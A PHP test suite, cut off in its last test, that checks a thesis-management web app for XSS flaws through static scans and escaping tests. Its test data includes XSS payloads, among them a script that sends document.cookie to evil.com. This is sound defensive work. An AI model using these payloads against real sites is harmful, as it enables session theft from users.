<?php

declare(strict_types=1);

$passed = 0;
$failed = 0;
$total = 0;

function it(string $description, callable $fn): void
{
    global $passed, $failed, $total;
    $total++;
    try {
        $fn();
        echo "  [PASS] {$description}\n";
        $passed++;
    } catch (\Throwable $e) {
        echo "  [FAIL] {$description}: " . $e->getMessage() . "\n";
        $failed++;
    }
}

function assertTrue(bool $condition, string $msg = "Expected true, got false"): void
{
    if (!$condition) {
        throw new \RuntimeException($msg);
    }
}

function assertFalse(bool $condition, string $msg = "Expected false, got true"): void
{
    if ($condition) {
        throw new \RuntimeException($msg);
    }
}

echo "============================================================\n";
echo "   SMART-THESIS: M7.1B3A HARDENED XSS TEST ORACLE & VALIDATION\n";
echo "============================================================\n\n";

$baseDir = dirname(__DIR__);

// Helper definition if not loaded from auth
if (!function_exists('htmlE')) {
    function htmlE($text): string
    {
        return htmlspecialchars((string)($text ?? ''), ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
    }
}

// ─────────────────────────────────────────────────────────────
// SUITE 1: PHP Output Encoding (<?= sinks) - Static Analysis
// ─────────────────────────────────────────────────────────────
echo "--- SUITE 1: PHP Output Encoding (Token-Aware Static Expression Analysis) ---\n";

$phpFiles = [];
$rii = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($baseDir));
foreach ($rii as $file) {
    if ($file->isFile() && $file->getExtension() === 'php') {
        $path = $file->getPathname();
        if (str_contains($path, '/vendor/') || str_contains($path, '\\vendor\\')) continue;
        if (str_contains($path, '/tests/') || str_contains($path, '\\tests\\')) continue;
        if (str_contains($path, '/scratch/') || str_contains($path, '\\scratch\\') ||
            str_contains($path, '/database/') || str_contains($path, '\\database\\') ||
            str_contains($path, '/dev_tools/') || str_contains($path, '\\dev_tools\\') ||
            str_contains($path, '/scripts/') || str_contains($path, '\\scripts\\')) {
            continue;
        }
        $phpFiles[] = $path;
    }
}

it("PHP-OUT-01: student_header.php escapes page_title", function () use ($baseDir) {
    $code = file_get_contents($baseDir . '/includes/student_header.php');
    assertTrue(
        str_contains($code, '<?= htmlE($page_title) ?>'),
        "student_header.php must escape \$page_title with htmlE()"
    );
});

// Strict safe functions: ONLY true HTML encoders, proven numeric/math, date, and safe token generators.
// Generic transformations REMOVED: urlencode, rawurlencode, json_encode, substr, mb_substr, implode,
// join, addslashes, nl2br, getFlash, renderAuditValue, http_build_query, currentName, trim, basename,
// str_replace, explode, strtoupper, strtolower.
$safeFuncs = [
    'htmlE', 'htmlspecialchars', 'htmlentities', 'h',
    'number_format', 'date', 'count', 'intval', 'floatval', 'round', 'ceil', 'floor',
    'str_pad', 'strlen', 'sizeof', 'min', 'max', 'abs', 'encodeId', 'array_sum', 'pi', 'sqrt', 'pow'
];

// Strict variable patterns: ONLY loop counters, security tokens, verified internal UI allowlists,
// and server-calculated numeric metrics.
// Generic string patterns REMOVED: status, type, role, actor_role, action, class, label, url, link,
// ip_address, date, deadline, student_code, mssv.
$safeVarPatterns = [
    // Loop counters & pagination indices
    '/^(?:i|idx|index|num|stt|stt\+\+|\+\+stt|w|page|total_pages)$/',
    // Security tokens
    '/csrf_token/i',
    // Proven internal UI lookup structures (strictly constrained maps)
    '/^(?:role_colors|role_icons|status_colors|status_labels|status_cfg|status_icons|statusData|sInfo|severityColor|scoreColor|themeColor|statusClass|badge_class|badge_icon|badge_label|o_class|o_bg|o_icon|f_class|f_bg|f_icon|prog_color|typeColor|topic_badge|outline_badge|outline_text|status_class|status_icon|status_text)$/',
    // Proven server-calculated metrics & numeric variables
    '/^(?:daysLeft|daysLeft21|overdue_days|avg_progress|completionRate|reg_progress|topic_rate|unread_count|total_required|conduct_points|percent|points|quotaNum|registered_count|eligible_count|total_count|pending_count|approved_count|count_pending|pagination_url)$/',
    // Strict numeric database fields (counts/stats)
    '/(?:^|_)count$/i',
    '/^stats$/i',
    '/^alloc_stats$/i',
    '/^countMap$/i',
    '/^critical_count$/i',
];

$isExprSafeTight = function (string $expr, array $safeVarPatterns, array $safeFuncs) use (&$isExprSafeTight): bool {
    $trimmed = trim($expr);
    if ($trimmed === '') return true;

    // Strip outer parentheses if the whole expression is enclosed: ( ... )
    while (str_starts_with($trimmed, '(') && str_ends_with($trimmed, ')')) {
        $depth = 0;
        $balanced = true;
        for ($i = 0; $i < strlen($trimmed) - 1; $i++) {
            if ($trimmed[$i] === '(') $depth++;
            elseif ($trimmed[$i] === ')') $depth--;
            if ($depth === 0) { $balanced = false; break; }
        }
        if ($balanced) {
            $trimmed = trim(substr($trimmed, 1, -1));
        } else {
            break;
        }
    }

    // Parse concatenation before prefix allowlists: every emitted operand must be safe.
    // Strings/functions nested in a condition are not split; ternary branches recurse below.
    $probe=token_get_all('<?php '.$trimmed.';');$depth=0;$parts=[];$part='';$topTernary=false;
    for($k=1;$k<count($probe)-1;$k++) {
        $t=$probe[$k];
        if(!is_array($t) && ($t==='(' || $t==='[' || $t==='{'))$depth++;
        elseif(!is_array($t) && ($t===')' || $t===']' || $t==='}'))$depth--;
        if($t==='?' && $depth===0)$topTernary=true;
        if($t==='.' && $depth===0){$parts[]=$part;$part='';}
        else $part.=is_array($t)?$t[1]:$t;
    }
    $parts[]=$part;
    if(!$topTernary && count($parts)>1) {
        foreach($parts as $operand)if(!$isExprSafeTight($operand,$safeVarPatterns,$safeFuncs))return false;
        return true;
    }

    // Strict literals
    if (in_array($trimmed, ['null', 'true', 'false', '0', '1', "''", '""', 'BASE_URL', 'LOGIN_PAGE'], true)) return true;
    if (preg_match('/^(?:\'[^\']*\'|\"[^\"]*\"|\d+(?:\.\d+)?|true|false|null|\x{221E})$/us', $trimmed)) return true;

    // Explicit type casts: (int), (float), (bool)
    if (preg_match('/^\s*\((?:int|float|bool|integer|boolean)\)/i', $trimmed)) return true;

    // Direct safe function call
    $funcList = implode('|', $safeFuncs);
    if (preg_match('/^\\\\?(?:' . $funcList . ')\s*\(/i', $trimmed)) {
        return true;
    }

    // Transformations on already html-encoded data (e.g. nl2br(htmlE($x)), strtoupper(substr(htmlE($x), 0, 1)))
    if (preg_match('/^(?:nl2br|strtoupper|strtolower|substr|mb_substr|trim|basename)\s*\(.*(?:htmlE|htmlspecialchars|htmlentities|h)\s*\(/i', $trimmed)) {
        return true;
    }
    // md5 hash string is safe hexadecimal
    if (preg_match('/^(?:strtoupper|strtolower|substr)\s*\(\s*\\\\?md5\s*\(/i', $trimmed)) {
        return true;
    }

    // Safe json_encode with HEX flags or wrapped in htmlE
    if (preg_match('/^\\\\?htmlE\s*\(\s*\\\\?json_encode\s*\(/i', $trimmed)) return true;
    if (preg_match('/^\\\\?json_encode\s*\(.*(?:JSON_HEX_TAG|JSON_HEX_APOS|JSON_HEX_QUOT|JSON_HEX_AMP)/i', $trimmed)) return true;

    // Server-generated security tokens & internal audit renderer
    if (preg_match('/^\\\\?CsrfManager::(?:getToken|getHiddenField|getFieldHtml)\s*\(/i', $trimmed)) return true;
    if (preg_match('/^renderAuditValue\s*\(/i', $trimmed)) return true;

    // Safe URL concatenation: BASE_URL . '/' . htmlE(...)
    if (preg_match('/^BASE_URL\s*\.\s*[\'"][^\'"]*[\'"]\s*\.\s*(?:\\\\?(?:htmlE|htmlspecialchars|h))\s*\(/i', $trimmed)) {
        return true;
    }

    // Math calculations without string concatenation or object operator
    if (!str_contains($trimmed, '->') && preg_match('/^[\(\s]*[\$\w\s\'\"\[\]\d]+(?:\*|\+|\-|\/|\%)\s*[\$\w\s\(\)\'\"\[\]\+\-\*\/\,\.\>\<\=\?\:\s\d]+$/', $trimmed)) {
        if (!preg_match('/\$[a-zA-Z_]\w*\s*\.\s*/', $trimmed) && !preg_match('/[\'\"]\s*\./', $trimmed)) {
            return true;
        }
    }

    // Token-aware static expression analysis
    $tokens = @token_get_all("<?php " . $trimmed . ";");
    if (empty($tokens)) return false;

    // Ternary checking
    $hasTernary = false;
    foreach ($tokens as $t) {
        if ($t === '?') { $hasTernary = true; break; }
    }
    if ($hasTernary) {
        $parenDepth = 0;
        $qPos = -1;
        $colonPos = -1;
        for ($i = 1; $i < count($tokens) - 1; $i++) {
            $tok = $tokens[$i];
            if ($tok === '(' || $tok === '[') $parenDepth++;
            elseif ($tok === ')' || $tok === ']') $parenDepth--;
            elseif ($tok === '?' && $parenDepth === 0 && $qPos === -1) $qPos = $i;
            elseif ($tok === ':' && $parenDepth === 0 && $qPos !== -1 && $colonPos === -1) $colonPos = $i;
        }
        if ($qPos !== -1 && $colonPos !== -1) {
            $b1 = '';
            for ($j = $qPos + 1; $j < $colonPos; $j++) {
                $b1 .= is_array($tokens[$j]) ? $tokens[$j][1] : $tokens[$j];
            }
            $b2 = '';
            for ($j = $colonPos + 1; $j < count($tokens) - 1; $j++) {
                $b2 .= is_array($tokens[$j]) ? $tokens[$j][1] : $tokens[$j];
            }
            if ($isExprSafeTight($b1, $safeVarPatterns, $safeFuncs) && $isExprSafeTight($b2, $safeVarPatterns, $safeFuncs)) {
                return true;
            }
        }
    }

    // Extract variables
    $varTokens = [];
    for ($i = 1; $i < count($tokens) - 1; $i++) {
        $tok = $tokens[$i];
        if (is_array($tok) && $tok[0] === T_VARIABLE) {
            $varName = ltrim($tok[1], '$');
            $varTokens[] = $varName;
        }
    }

    if (empty($varTokens)) {
        return false;
    }

    // Method calls like $obj->method() are NOT safe variables
    for ($i = 1; $i < count($tokens) - 1; $i++) {
        $tok = $tokens[$i];
        if (is_array($tok) && $tok[0] === T_OBJECT_OPERATOR) {
            return false; // Method call on object
        }
    }

    // Check if all variables match safe patterns
    foreach ($varTokens as $vn) {
        $matched = false;
        foreach ($safeVarPatterns as $p) {
            if (preg_match($p, $vn)) {
                $matched = true;
                break;
            }
        }
        if (!$matched) {
            return false;
        }
    }

    return true;
};

it("ORACLE-CONCAT: literal plus encoded output is safe; unencoded operands remain rejected", function () use ($isExprSafeTight,$safeVarPatterns,$safeFuncs) {
    assertTrue($isExprSafeTight("'Label: '.htmlE(\$input)",$safeVarPatterns,$safeFuncs));
    assertFalse($isExprSafeTight("'Label: '.\$_GET['title']",$safeVarPatterns,$safeFuncs));
    assertFalse($isExprSafeTight("htmlE(\$input).\$_GET['title']",$safeVarPatterns,$safeFuncs));
    assertTrue($isExprSafeTight("\$flag ? 'Unavailable' : (\$other ? 'Fallback' : 'Mode: '.htmlE(\$mode))",$safeVarPatterns,$safeFuncs));
    assertFalse($isExprSafeTight("\$flag ? 'Unavailable' : (\$other ? 'Fallback' : 'Mode: '.\$mode)",$safeVarPatterns,$safeFuncs));
});

it("PHP-OUT-02: Presentation expressions comply with hardened token-aware analysis", function () use ($phpFiles, $baseDir, $isExprSafeTight, $safeVarPatterns, $safeFuncs) {
    $violations = [];
    foreach ($phpFiles as $file) {
        $rel = str_replace($baseDir . '/', '', $file);
        if (str_starts_with($rel, 'includes/') || str_contains($rel, '/includes/')) {
            continue;
        }
        $code = file_get_contents($file);
        if (preg_match_all('/<\?=\s*(.*?)\s*\?>/s', $code, $matches, PREG_OFFSET_CAPTURE)) {
            foreach ($matches[1] as $match) {
                $expr = trim($match[0]);
                // Check if this expression is confirmed unsafe or unencoded user input
                if (!$isExprSafeTight($expr, $safeVarPatterns, $safeFuncs)) {
                    // Check if it's an unencoded user-controlled or database string field
                    if (preg_match('/(?:name|title|reason|message|email|username|full_name|lecturer|expertise|department|topic_title|desc|description|address|phone|comment|analysis|evidence_url|link|url)\b/i', $expr)) {
                        // Exclude purely literal string comparisons or matches
                        if (!preg_match('/^[\'"][^\'"]*[\'"]$/', $expr)) {
                            $lineNum = substr_count(substr($code, 0, $match[1]), "\n") + 1;
                            $violations[] = "$rel:$lineNum -> confirmed unsafe sink: $expr";
                        }
                    }
                }
            }
        }
    }
    assertTrue(empty($violations), "Found confirmed unescaped PHP outputs:\n" . implode("\n", $violations));
});

// ─────────────────────────────────────────────────────────────
// SUITE 2: DOM XSS Sinks (innerHTML / outerHTML / insertAdjacentHTML)
// ─────────────────────────────────────────────────────────────
echo "\n--- SUITE 2: DOM XSS Sinks ---\n";

it("DOM-01: No document.write usage", function () use ($phpFiles) {
    foreach ($phpFiles as $file) {
        $code = file_get_contents($file);
        assertFalse(str_contains($code, 'document.write('), "document.write found in " . basename($file));
    }
});

it("DOM-02: No eval usage", function () use ($phpFiles) {
    foreach ($phpFiles as $file) {
        $code = file_get_contents($file);
        assertFalse(str_contains($code, 'eval('), "eval found in " . basename($file));
    }
});

it("DOM-03: No new Function() usage", function () use ($phpFiles) {
    foreach ($phpFiles as $file) {
        $code = file_get_contents($file);
        assertFalse(str_contains($code, 'new Function('), "new Function() found in " . basename($file));
    }
});

it("DOM-04: innerHTML assignments with dynamic data use escapeHtml/escHtml", function () use ($phpFiles, $baseDir) {
    $violations = [];
    foreach ($phpFiles as $file) {
        $rel = str_replace($baseDir . '/', '', $file);
        $code = file_get_contents($file);
        if (preg_match_all('/innerHTML\s*=\s*`[^`]*\$\{([^}]+)\}[^`]*`;/', $code, $matches, PREG_SET_ORDER)) {
            foreach ($matches as $match) {
                $expr = $match[0];
                $inner = $match[1];
                $lineNum = 1;
                foreach (explode("\n", $code) as $line) {
                    if (str_contains($line, $inner)) break;
                    $lineNum++;
                }
                if (preg_match('/\.(title|name|reason|message|email|username|full_name|lecturer|expertise|department|topic_title|status|type|content|text|desc|description|address|phone|url|link|label|value)/', $inner)) {
                    if (!preg_match('/escapeHtml\(|escHtml\(/', $expr)) {
                        $violations[] = "$rel:$lineNum -> unescaped dynamic innerHTML: $inner";
                    }
                }
            }
        }
    }
    assertTrue(empty($violations), "Found unescaped dynamic innerHTML with text content:\n" . implode("\n", $violations));
});

it("DOM-05: Inline event handlers with dynamic values use json_encode or escapeHtml", function () use ($phpFiles, $baseDir) {
    $violations = [];
    foreach ($phpFiles as $file) {
        $rel = str_replace($baseDir . '/', '', $file);
        $code = file_get_contents($file);
        if (preg_match_all('/on\w+\s*=\s*"[^"]*\$\{([^}]+)\}[^"]*"/', $code, $matches, PREG_SET_ORDER)) {
            foreach ($matches as $match) {
                $expr = $match[0];
                $inner = $match[1];
                $lineNum = 1;
                foreach (explode("\n", $code) as $line) {
                    if (str_contains($line, $inner)) break;
                    $lineNum++;
                }
                if (preg_match('/\.(title|name|reason|message|email|username|full_name|lecturer|expertise|department|topic_title|status|type|content|text|desc|description|address|phone|url|link|label|value)/', $inner)) {
                    if (!preg_match('/json_encode\(|escapeHtml\(|htmlE\(/', $expr)) {
                        $violations[] = "$rel:$lineNum -> unescaped dynamic inline event handler: $inner";
                    }
                }
            }
        }
    }
    assertTrue(empty($violations), "Found unescaped dynamic inline handlers with text content:\n" . implode("\n", $violations));
});

// ─────────────────────────────────────────────────────────────
// SUITE 3: Specific Remediation Verification
// ─────────────────────────────────────────────────────────────
echo "\n--- SUITE 3: Specific Remediation Verification ---\n";

it("REMED-01: src/student/topics.php escapes AI reason", function () use ($baseDir) {
    $code = file_get_contents($baseDir . '/student/topics.php');
    assertTrue(
        str_contains($code, "<?= htmlE(\$t['reason']) ?>"),
        "topics.php must escape AI reason with htmlE()"
    );
});

it("REMED-02: src/student/recommendations.php uses escapeHtml for detail modal", function () use ($baseDir) {
    $code = file_get_contents($baseDir . '/student/recommendations.php');
    assertTrue(
        str_contains($code, 'const escItemTitle = escapeHtml(') &&
        str_contains($code, 'const escItemDesc = escapeHtml(') &&
        str_contains($code, 'const escItemLecturer = escapeHtml('),
        "recommendations.php must escape detail modal fields"
    );
});

it("REMED-03: src/admin/students.php escapes table row innerHTML", function () use ($baseDir) {
    $code = file_get_contents($baseDir . '/admin/students.php');
    assertTrue(
        str_contains($code, 'escUsername') && str_contains($code, 'escapeHtml'),
        "students.php must use escaped variables for innerHTML"
    );
});

it("REMED-04: src/admin/lecturers.php escapes Excel preview rows", function () use ($baseDir) {
    $code = file_get_contents($baseDir . '/admin/lecturers.php');
    assertTrue(
        str_contains($code, "escapeHtml(String(row[0]") &&
        str_contains($code, "escapeHtml(String(row[1]") &&
        str_contains($code, "escapeHtml(String(row[2]"),
        "lecturers.php must escape Excel preview data"
    );
});

it("REMED-05: src/student/final-submission.php escapes filename in innerHTML", function () use ($baseDir) {
    $code = file_get_contents($baseDir . '/student/final-submission.php');
    assertTrue(
        str_contains($code, 'escapeHtml(this.files[0].name)'),
        "final-submission.php must escape filename before innerHTML"
    );
});

it("REMED-06: src/student/logbook.php renders check-in QR safely without unescaped JS URL or external QR API", function () use ($baseDir) {
    $code = file_get_contents($baseDir . '/student/logbook.php');
    $safeJsQr = str_contains($code, 'text: <?= json_encode($qr_url') && str_contains($code, 'JSON_HEX_') && !str_contains($code, 'api.qrserver.com');
    $safeOfflineQr = str_contains($code, 'SimpleQR::getBase64($qr_url)')
        && str_contains($code, 'htmlE($qr_checkin_image)')
        && !str_contains($code, 'api.qrserver.com')
        && !preg_match('/<script\b[^>]*>[\s\S]*\$qr_url[\s\S]*<\/script>/', $code);
    assertTrue(
        $safeOfflineQr || $safeJsQr,
        "logbook.php must render check-in QR via offline SimpleQR + htmlE() or json_encode with JSON_HEX flags and no external qrserver API"
    );
});

it("REMED-07: src/student/topics.php uses json_encode with HTML encoding for modal title", function () use ($baseDir) {
    $code = file_get_contents($baseDir . '/student/topics.php');
    assertFalse(
        str_contains($code, "addslashes(\$t['title'])"),
        "topics.php must not use addslashes for inline JS; use json_encode"
    );
    assertTrue(
        str_contains($code, "json_encode(\$t['title']"),
        "topics.php must use json_encode for inline JS string"
    );
});

it("REMED-08: src/admin/approve_topics.php escapes AI analysis before <br> replacement", function () use ($baseDir) {
    $code = file_get_contents($baseDir . '/admin/approve_topics.php');
    assertTrue(
        str_contains($code, 'escapeHtml(data.analysis).replace(/\\n/g, \'<br>\')'),
        "approve_topics.php must escape data.analysis before inserting <br>"
    );
});

// ─────────────────────────────────────────────────────────────
// SUITE 4: HTML Helper Availability & Verification
// ─────────────────────────────────────────────────────────────
echo "\n--- SUITE 4: Helper Availability & Semantics ---\n";

it("HELPER-01: htmlE() enforces ENT_QUOTES and UTF-8 in includes/auth.php", function () use ($baseDir) {
    $code = file_get_contents($baseDir . '/includes/auth.php');
    assertTrue(str_contains($code, 'function htmlE('), "htmlE() must be defined in auth.php");
    assertTrue(str_contains($code, 'ENT_QUOTES'), "htmlE() must enforce ENT_QUOTES");
    assertTrue(str_contains($code, 'UTF-8'), "htmlE() must enforce UTF-8");
});

it("HELPER-02: escapeHtml() is defined in includes/header.php", function () use ($baseDir) {
    $code = file_get_contents($baseDir . '/includes/header.php');
    assertTrue(str_contains($code, 'function escapeHtml('), "escapeHtml() must be defined in header.php");
});

// ─────────────────────────────────────────────────────────────
// SUITE 5: Non-Encoding Function Negative Controls (Section 14)
// ─────────────────────────────────────────────────────────────
echo "\n--- SUITE 5: Non-Encoding Functions Negative Controls ---\n";

it("NEG-01: trim(\$userInput) is flagged as unsafe by static analyzer", function () use ($isExprSafeTight, $safeVarPatterns, $safeFuncs) {
    assertFalse($isExprSafeTight('trim($userInput)', $safeVarPatterns, $safeFuncs), "trim() alone must NOT be treated as XSS safe");
});

it("NEG-02: basename(\$userInput) is flagged as unsafe by static analyzer", function () use ($isExprSafeTight, $safeVarPatterns, $safeFuncs) {
    assertFalse($isExprSafeTight('basename($userInput)', $safeVarPatterns, $safeFuncs), "basename() alone must NOT be treated as XSS safe");
});

it("NEG-03: nl2br(\$userInput) is flagged as unsafe without prior htmlE()", function () use ($isExprSafeTight, $safeVarPatterns, $safeFuncs) {
    assertFalse($isExprSafeTight('nl2br($userInput)', $safeVarPatterns, $safeFuncs), "nl2br() without htmlE must be flagged unsafe");
    assertTrue($isExprSafeTight('nl2br(htmlE($userInput))', $safeVarPatterns, $safeFuncs), "nl2br(htmlE()) must be recognized safe");
});

it("NEG-04: addslashes(\$userInput) is flagged as unsafe", function () use ($isExprSafeTight, $safeVarPatterns, $safeFuncs) {
    assertFalse($isExprSafeTight('addslashes($userInput)', $safeVarPatterns, $safeFuncs), "addslashes() must NOT be treated as XSS safe");
});

it("NEG-05: substr(\$userInput, 0, 50) is flagged as unsafe without prior htmlE()", function () use ($isExprSafeTight, $safeVarPatterns, $safeFuncs) {
    assertFalse($isExprSafeTight('substr($userInput, 0, 50)', $safeVarPatterns, $safeFuncs), "substr() alone must be flagged unsafe");
    assertTrue($isExprSafeTight('substr(htmlE($userInput), 0, 50)', $safeVarPatterns, $safeFuncs), "substr(htmlE()) must be recognized safe");
});

it("NEG-06: strtoupper(\$userInput) is flagged as unsafe without prior htmlE()", function () use ($isExprSafeTight, $safeVarPatterns, $safeFuncs) {
    assertFalse($isExprSafeTight('strtoupper($userInput)', $safeVarPatterns, $safeFuncs), "strtoupper() alone must be flagged unsafe");
    assertTrue($isExprSafeTight('strtoupper(substr(htmlE($userInput), 0, 1))', $safeVarPatterns, $safeFuncs), "strtoupper(substr(htmlE())) must be recognized safe");
});

it("NEG-07: implode('', \$userControlledArray) is flagged as unsafe", function () use ($isExprSafeTight, $safeVarPatterns, $safeFuncs) {
    assertFalse($isExprSafeTight("implode('', \$userControlledArray)", $safeVarPatterns, $safeFuncs), "implode() must NOT be treated as XSS safe");
});

// ─────────────────────────────────────────────────────────────
// SUITE 6: JSON Script Context Negative Controls (Section 4 & 15)
// ─────────────────────────────────────────────────────────────
echo "\n--- SUITE 6: JSON Context Negative Controls ---\n";

it("JSON-01: Plain json_encode with UNESCAPED_SLASHES preserves </script> in script context", function () {
    $payload = '</script><script>alert(1)</script>';
    $unescapedSlash = json_encode($payload, JSON_UNESCAPED_SLASHES);
    assertTrue(str_contains($unescapedSlash, '</script>'), "Without JSON_HEX_TAG, </script> sequence is preserved");
    $hexEncoded = json_encode($payload, JSON_HEX_TAG);
    assertFalse(str_contains($hexEncoded, '</script>'), "With JSON_HEX_TAG, </script> sequence is neutralized to unicode");
});

it("JSON-02: Hardened json_encode with HEX flags neutralizes script context breakouts", function () {
    $payload = '</script><script>alert("xss")</script>\'\\';
    $hexEncoded = json_encode($payload, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP);
    assertFalse(str_contains($hexEncoded, '<'), "Hardened JSON_HEX must escape < to \\u003C");
    assertFalse(str_contains($hexEncoded, '>'), "Hardened JSON_HEX must escape > to \\u003E");
    assertFalse(str_contains($hexEncoded, "'"), "Hardened JSON_HEX must escape ' to \\u0027");
    assertTrue(str_contains($hexEncoded, '\u003C\/script\u003E') || str_contains($hexEncoded, '\u003C/script\u003E'), "Must convert tags to unicode escape sequences");
});

it("JSON-03: Static analyzer rejects raw json_encode without HEX flags in presentation", function () use ($isExprSafeTight, $safeVarPatterns, $safeFuncs) {
    assertFalse($isExprSafeTight('json_encode($data)', $safeVarPatterns, $safeFuncs), "Raw json_encode must be flagged by static analyzer");
    assertTrue($isExprSafeTight('json_encode($data, JSON_HEX_TAG | JSON_HEX_APOS)', $safeVarPatterns, $safeFuncs), "HEX json_encode must be accepted");
});

// ─────────────────────────────────────────────────────────────
// SUITE 7: URL Context Negative Controls (Section 5, 6, 16)
// ─────────────────────────────────────────────────────────────
echo "\n--- SUITE 7: URL Context Negative Controls ---\n";

it("URL-01: Dangerous schemes (javascript:, data:) are rejected by URL safety validation", function () {
    $dangerousUrls = [
        'javascript:alert(1)',
        'JAVASCRIPT:alert(1)',
        'data:text/html,<script>alert(1)</script>',
        'vbscript:msgbox(1)'
    ];
    foreach ($dangerousUrls as $url) {
        $isSafe = (bool)preg_match('#^https?://#i', $url);
        assertFalse($isSafe, "Dangerous scheme must be rejected: $url");
    }
});

it("URL-02: urlencode alone does not neutralize javascript: pseudo-protocol", function () {
    $payload = 'javascript:alert(1)';
    $urlEncoded = urlencode($payload);
    assertTrue(str_contains($urlEncoded, 'javascript'), "urlencode preserves protocol identifier prefix");
});

it("URL-03: getUrl() method calls are not unconditionally whitelisted", function () use ($isExprSafeTight, $safeVarPatterns, $safeFuncs) {
    assertFalse($isExprSafeTight('$service->getUrl($filePath)', $safeVarPatterns, $safeFuncs), "Unwrapped getUrl() must not be unconditionally whitelisted");
    assertTrue($isExprSafeTight('htmlE($service->getUrl($filePath))', $safeVarPatterns, $safeFuncs), "htmlE(getUrl()) must be recognized safe");
});

// ─────────────────────────────────────────────────────────────
// SUITE 8: Stored-XSS Synthetic Rendering Negative Controls (Section 17)
// ─────────────────────────────────────────────────────────────
echo "\n--- SUITE 8: Stored-XSS Synthetic Rendering Controls ---\n";

it("STORED-01: Synthetic student profile bio renders safely as escaped text", function () {
    $storedPayload = '<img src=x onerror=alert("student_bio_xss")>';
    $rendered = htmlE($storedPayload);
    assertFalse(str_contains($rendered, '<img'), "Executable img tag must not appear in rendered output");
    assertTrue(str_contains($rendered, '&lt;img src=x onerror=alert(&quot;student_bio_xss&quot;)&gt;'), "Payload must be strictly HTML encoded");
});

it("STORED-02: Synthetic enterprise evaluation reason renders safely as escaped text", function () {
    $storedPayload = '<script>fetch("http://evil.com/leak?c="+document.cookie)</script>';
    $rendered = htmlE($storedPayload);
    assertFalse(str_contains($rendered, '<script>'), "Executable script tag must not appear in rendered output");
    assertTrue(str_contains($rendered, '&lt;script&gt;'), "Payload must be strictly HTML encoded");
});

it("STORED-03: Synthetic topic title renders safely as escaped text", function () {
    $storedPayload = 'Hệ thống AI "><svg onload=alert(1)>';
    $rendered = htmlE($storedPayload);
    assertFalse(str_contains($rendered, '<svg'), "Executable svg tag must not appear in rendered output");
    assertTrue(str_contains($rendered, '&quot;&gt;&lt;svg onload=alert(1)&gt;'), "Quotes and brackets must be strictly escaped");
});

it("STORED-04: Synthetic notification comment renders safely as escaped text", function () {
    $storedPayload = 'Hello <a href="javascript:alert(1)">Click</a>';
    $rendered = htmlE($storedPayload);
    assertFalse(str_contains($rendered, '<a href='), "Executable link tag must not appear in rendered output");
    assertTrue(str_contains($rendered, '&lt;a href=&quot;javascript:alert(1)&quot;&gt;'), "Anchor tags must be neutralized");
});

// ─────────────────────────────────────────────────────────────
// SUITE 9: AI Output Neutralization Negative Controls (Section 18)
// ─────────────────────────────────────────────────────────────
echo "\n--- SUITE 9: AI Output Neutralization Controls ---\n";

it("AI-01: Mock AI response with script breakout is safely escaped", function () {
    $mockAiResponse = "</script><script>alert('ai_injection')</script>";
    $rendered = htmlE($mockAiResponse);
    assertFalse(str_contains($rendered, '<script>'), "AI script tags must not be rendered raw");
    assertTrue(str_contains($rendered, '&lt;/script&gt;&lt;script&gt;'), "AI script tags must be converted to entities");
});

it("AI-02: Mock AI response with img onerror is safely escaped", function () {
    $mockAiReason = "<img onerror='alert(document.domain)' src='invalid'>";
    $rendered = htmlE($mockAiReason);
    assertFalse(str_contains($rendered, '<img'), "AI image tags must not be rendered raw");
    assertTrue(str_contains($rendered, '&lt;img onerror=&#039;alert(document.domain)&#039;'), "Single quotes and tags must be neutralized");
});

it("AI-03: nl2br(htmlE()) preserves line breaks while neutralizing injection", function () {
    $mockAiWithBreaks = "First analysis line\n<script>alert(1)</script>\nSecond line";
    $rendered = nl2br(htmlE($mockAiWithBreaks));
    assertFalse(str_contains($rendered, '<script>'), "Script tags must not be executable");
    assertTrue(str_contains($rendered, '<br />') || str_contains($rendered, '<br>'), "Line breaks must be formatted as <br>");
    assertTrue(str_contains($rendered, '&lt;script&gt;alert(1)&lt;/script&gt;'), "Script tags must be fully encoded");
});

// ─────────────────────────────────────────────────────────────
// SUITE 10: DOM Oracle & Client-Side Neutralization (Section 19)
// ─────────────────────────────────────────────────────────────
echo "\n--- SUITE 10: DOM Oracle Verification ---\n";

it("DOM-ORACLE-01: escapeHtml() correctly encodes &, <, >, \", '", function () {
    $testEscape = function (?string $text): string {
        if ($text === null || $text === '') return '';
        $map = [
            '&' => '&amp;',
            '<' => '&lt;',
            '>' => '&gt;',
            '"' => '&quot;',
            "'" => '&#039;'
        ];
        return str_replace(array_keys($map), array_values($map), $text);
    };

    $raw = '& < > " \'';
    $escaped = $testEscape($raw);
    assertTrue($escaped === '&amp; &lt; &gt; &quot; &#039;', "All special characters must be properly mapped");
});

it("DOM-ORACLE-02: escapeHtml() safely handles null and undefined values", function () {
    $testEscape = function (?string $text): string {
        if ($text === null || $text === '') return '';
        $map = ['&' => '&amp;', '<' => '&lt;', '>' => '&gt;', '"' => '&quot;', "'" => '&#039;'];
        return str_replace(array_keys($map), array_values($map), $text);
    };

    assertTrue($testEscape(null) === '', "Null must return empty string");
    assertTrue($testEscape('') === '', "Empty string must return empty string");
});

it("DOM-ORACLE-03: Malicious DOM payload is neutralized before insertion", function () {
    $maliciousDom = '<img src=x onerror="fetch(\'/leak?c=\'+document.cookie)">';
    $testEscape = function (string $text): string {
        $map = ['&' => '&amp;', '<' => '&lt;', '>' => '&gt;', '"' => '&quot;', "'" => '&#039;'];
        return str_replace(array_keys($map), array_values($map), $text);
    };
    $safeDom = $testEscape($maliciousDom);
    assertFalse(str_contains($safeDom, '<img'), "DOM XSS payload must not retain HTML tags");
    assertTrue(str_contains($safeDom, '&lt;img src=x onerror=&quot;fetch'), "Tags and quotes must be HTML entities");
});


// Exercise the actual standalone renderer, including paragraphs and table rows.
it('DOC-OUT-01: all document templates encode hostile source and field values', function (): void {
    require_once __DIR__.'/../modules/Academic/Domain/AcademicDocumentTemplateCatalog.php';
    require_once __DIR__.'/../modules/Academic/Presentation/AcademicDocumentRenderer.php';
    $payloads = [
        '<script>alert(1)</script>',
        '"><img src=x onerror=alert(1)>',
        "' onmouseover='alert(1)",
        'javascript:alert(1)',
        '</textarea><svg onload=alert(1)>',
        "line one\n<img src=x onerror=alert(1)>",
        "invalid\xC3\x28<script>alert(1)</script>",
    ];
    foreach (\SmartThesis\Modules\Academic\Domain\AcademicDocumentTemplateCatalog::all() as $template) {
        foreach ($payloads as $payload) {
            $person = array_fill_keys(['department','topic_title','student_name','class_name','supervisor_name',
